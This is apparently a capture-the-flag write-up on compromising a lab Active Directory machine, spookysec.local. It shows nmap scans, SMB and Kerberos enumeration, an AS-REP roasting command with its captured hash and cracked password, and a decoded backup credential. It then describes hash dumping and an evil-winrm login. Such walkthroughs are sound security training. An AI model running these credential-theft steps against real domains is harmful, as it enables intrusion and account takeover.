first enumeration with nmap 

```shell
Nmap scan report for 10.10.140.55
Host is up (0.20s latency).
Not shown: 65515 closed tcp ports (conn-refused)
PORT      STATE    SERVICE
88/tcp    open     kerberos-sec
135/tcp   open     msrpc
139/tcp   open     netbios-ssn
389/tcp   open     ldap
445/tcp   open     microsoft-ds
464/tcp   open     kpasswd5
593/tcp   open     http-rpc-epmap
3389/tcp  open     ms-wbt-server
9389/tcp  open     adws
32462/tcp filtered unknown
47001/tcp open     winrm
49664/tcp open     unknown
49665/tcp open     unknown
49667/tcp open     unknown
49669/tcp open     unknown
49670/tcp open     unknown
49671/tcp open     unknown
49673/tcp open     unknown
49684/tcp open     unknown
49695/tcp open     unknown

Read data files from: /usr/bin/../share/nmap
# Nmap done at Mon Aug 28 21:06:31 2023 -- 1 IP address (1 host up) scanned in 102.92 seconds
```
first we run a full port nmap scan to know what ports are open on the machine. let's run nmap scripts scan.

```
# Nmap 7.94 scan initiated Mon Aug 28 21:09:12 2023 as: nmap -sC -sV -T4 -oN normal.txt -p 88,135,139,389,445,464,593,3389,9389 -Pn 10.10.140.55
Nmap scan report for 10.10.140.55
Host is up (0.26s latency).

PORT     STATE SERVICE       VERSION
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2023-08-28 20:09:19Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: spookysec.local0., Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info: 
|   Target_Name: THM-AD
|   NetBIOS_Domain_Name: THM-AD
|   NetBIOS_Computer_Name: ATTACKTIVEDIREC
|   DNS_Domain_Name: spookysec.local
|   DNS_Computer_Name: AttacktiveDirectory.spookysec.local
|   Product_Version: 10.0.17763
|_  System_Time: 2023-08-28T20:09:42+00:00
| ssl-cert: Subject: commonName=AttacktiveDirectory.spookysec.local
| Not valid before: 2023-08-27T20:05:03
|_Not valid after:  2024-02-26T20:05:03
|_ssl-date: 2023-08-28T20:09:53+00:00; 0s from scanner time.
9389/tcp open  mc-nmf        .NET Message Framing
Service Info: Host: ATTACKTIVEDIREC; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2023-08-28T20:09:43
|_  start_date: N/A
| smb2-security-mode: 
|   3:1:1: 
|_    Message signing enabled and required

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Mon Aug 28 21:10:02 2023 -- 1 IP address (1 host up) scanned in 50.38 seconds
```
now we know what services are running on those ports.  add `spookysec.local` to `/etc/hosts` file.


## Enumerating SMB

```shell
┌──(n16hth4wk👽n16hth4wk-sec)-[~/Documents/THM/ActiveDir]
└─$ smbclient -L //10.10.140.55/ -N                         
Anonymous login successful

        Sharename       Type      Comment
        ---------       ----      -------
Reconnecting with SMB1 for workgroup listing.
do_connect: Connection to 10.10.140.55 failed (Error NT_STATUS_RESOURCE_NAME_NOT_FOUND)
Unable to connect with SMB1 -- no workgroup available
```
checking smb for anonymously available shares, got nothing. 


## Enumerating kerberos

![[Pasted image 20230828221933.png]]
using kerbrute to enumerate for username, we got a kerberos user hash. 

```shell
$krb5asrep$18$svc-admin@SPOOKYSEC.LOCAL:c6d986c8b3560774694fbcb065ff063d$70ece6d536757140ed55fcb132bec3a64b18c96cd4d1f88067eadd762cb286ed27177b642e9f54c7adf7c54d9b5b218845c51707f807a362f3d30b8b49b418ed46127d8bb6263987e9bf7dcf1c4e6557fc41762608d5a0fdf786da0aa181b485ea792157c47763b058ba75df97c3810ce934fb96e1a6ee02ce59dc18ca3fb1ad4a4405cb8b7ab59e7033a20d0206029e034d5c50276d745ae5653a06877bce7e60bd1bd7f507764cc08874dac393d97248bfc92dbd8547ec6bdbd36397baeb68ce63a3f398274a6eedc5c7b97880907bc198ef68985c0d7202e5d077df21e97b6f7812e06cb5eb5d5111bbd110a1fafd2e558c48b6fe910dd8ea34f1e1555288974a70458ab2
```

```
impacket-GetNPUsers -usersfile users.txt -outputfile hash.txt -format hashcat  -dc-ip 10.10.140.55 spookysec.local/
```
use impacket tool to get a right hash so we can crack it.

![[Pasted image 20230828222640.png]]
we cracked the hash success. `management2005`.

![[Pasted image 20230828223030.png]]
logged in rdp using the creds. 

![[Pasted image 20230828224307.png]]
tried to check for shares on smb server, we can see the backup share. 

![[Pasted image 20230828224433.png]]
found a file in the smbclient, download the file into our host.

```shell
┌──(n16hth4wk👽n16hth4wk-sec)-[~/Documents/THM/ActiveDir]
└─$ cat backup_credentials.txt 
YmFja3VwQHNwb29reXNlYy5sb2NhbDpiYWNrdXAyNTE3ODYw                                 

┌──(n16hth4wk👽n16hth4wk-sec)-[~/Documents/THM/ActiveDir]
└─$ echo "YmFja3VwQHNwb29reXNlYy5sb2NhbDpiYWNrdXAyNTE3ODYw" | base64 -d
backup@spookysec.local:backup2517860                                             
```

![[Pasted image 20230828224820.png]]
login rdp using the creds found earlier.

![[Pasted image 20230828225145.png]]
in the desktop dir of user `backup`, found a privesc note. it might be a potential password. 

![[Pasted image 20230828225128.png]]

![[Pasted image 20230828230142.png]]
using impacket-secret dump to dump the hashes, we got to see the admin hash.

![[Pasted image 20230828230327.png]]
using `evil-winrm` we logged in.

